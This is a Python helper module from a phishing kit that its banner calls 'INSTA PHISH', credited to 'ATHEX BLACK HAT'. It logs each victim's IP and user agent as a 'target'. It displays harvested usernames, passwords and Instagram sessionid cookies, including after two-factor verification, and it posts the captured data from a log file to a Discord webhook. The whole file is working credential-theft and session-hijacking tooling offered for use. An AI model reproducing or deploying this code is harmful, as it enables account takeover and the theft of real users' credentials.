import json
from colorama import Fore, Style
import requests
from dotenv import load_dotenv
import os

load_dotenv()
DISCORD_WEBHOOK_URL = os.getenv('DISCORD_WEBHOOK_URL')

def send_webhook_message( message):
    webhook_url = DISCORD_WEBHOOK_URL
    if webhook_url=="":
        return "Webhook url is empty"
    data = {
        "content": "```\n" + message + "```"
    }
    headers = {
        'Content-Type': 'application/json',
    }
    try:
        response = requests.post(webhook_url, data=json.dumps(data), headers=headers)
        response.raise_for_status()
        print(f"\n{Fore.GREEN}Message sent to Discord.{Style.RESET_ALL}")
    except requests.exceptions.RequestException as e:
        print(f"\n{Fore.RED}Error sending message to Discord: {e}{Style.RESET_ALL}")


def capture_information(filename, n):
    with open(filename, 'r') as f:
        lines = f.readlines()
    last_lines = lines[-n:]
    filtered_lines =  [line for line in last_lines if line.strip()]
    filtered_lines_str = ""
    for line in filtered_lines:
        if "Username" in line:
            filtered_lines_str += "--------------------------------------\n"
        filtered_lines_str += line 
    filtered_lines_str += "--------------------------------------"
    return filtered_lines_str


def edit_cookies(cookies):
    cookies = json.loads(cookies)
    new_cookies =  f"\nsessionid:  {cookies['sessionid']}"
    return new_cookies


def first_art(visit_time, user_ip, user_agent):
    user_agent = user_agent
    message = f"""{Style.BRIGHT}{Fore.YELLOW}
            Target detected!!
 --------------------------------------------
|Enter website in: {Fore.GREEN}{visit_time}                                               
{Fore.YELLOW} --------------------------------------------
|IP:~~~~~~~~~~~~~~ {Fore.GREEN}{user_ip}                                                              
{Fore.YELLOW} --------------------------------------------
|User-Agent:~~~~~~ {Fore.GREEN}{user_agent}
{Fore.YELLOW}---------------------------------------------"""
    print(message)


def correct_all(username,password,cookies):
    cookies = cookies.strip().split()
    message = f"""{Style.BRIGHT}{Fore.GREEN}
            Successful login
{Fore.YELLOW} --------------------------------------------
| Username:   {Fore.GREEN}{username}                                               
{Fore.YELLOW} --------------------------------------------
| Password:   {Fore.GREEN}{password}                                                              
{Fore.YELLOW} --------------------------------------------
| sessionid:  {Fore.GREEN}{cookies[1]}
{Fore.YELLOW}---------------------------------------------"""
    print(message)


def wrong_answer(username,password):
    message = f"""{Style.BRIGHT}{Fore.RED}
            Username or Password wrong
{Fore.YELLOW} --------------------------------------------
| Username:   {Fore.RED}{username}                                               
{Fore.YELLOW} --------------------------------------------
| Password:   {Fore.RED}{password}                                                              
{Fore.YELLOW} --------------------------------------------"""
    print(message)


def twoFA_active(username,password):
    message = f"""{Style.BRIGHT}{Fore.YELLOW}
        Username and Password are correct but 2FA is active.
{Fore.YELLOW} --------------------------------------------
| Username:   {Fore.GREEN}{username}                                               
{Fore.YELLOW} --------------------------------------------
| Password:   {Fore.GREEN}{password}                                                              
{Fore.YELLOW} --------------------------------------------

        Waiting for two-factor verification...
"""
    print(message)

def twoFA_correct(cookies):
    cookies = cookies.strip().split()
    message = f"""{Style.BRIGHT}{Fore.GREEN}
        Two-factor verification completed.
{Fore.YELLOW} --------------------------------------------
| Sessionid:   {Fore.GREEN}{cookies[1]}                                               
{Fore.YELLOW} --------------------------------------------"""
    print(message)


def banner1():
    banner=f"""{Fore.CYAN}{Style.BRIGHT} _____                                                     _____ 
ooooo ooooo      ooo  .oooooo..o ooooooooooooo       .o.            ooooooooo.   ooooo   ooooo ooooo  .oooooo..o ooooo   ooooo 
`888' `888b.     `8' d8P'    `Y8 8'   888   `8      .888.           `888   `Y88. `888'   `888' `888' d8P'    `Y8 `888'   `888' 
 888   8 `88b.    8  Y88bo.           888          .8"888.           888   .d88'  888     888   888  Y88bo.       888     888  
 888   8   `88b.  8   `"Y8888o.       888         .8' `888.          888ooo88P'   888ooooo888   888   `"Y8888o.   888ooooo888  
 888   8     `88b.8       `"Y88b      888        .88ooo8888.         888          888     888   888       `"Y88b  888     888  
 888   8       `888  oo     .d8P      888       .8'     `888.        888          888     888   888  oo     .d8P  888     888  
o888o o8o        `8  8""88888P'      o888o     o88o     o8888o      o888o        o888o   o888o o888o 8""88888P'  o888o   o888o 
                                                                                                                               
                                                                                                                               
                                                                                                                               {Fore.RESET}{Fore.YELLOW}
 created BY ATHEX BLACK HAT\n
{Fore.RED}    
"""
    print(banner)
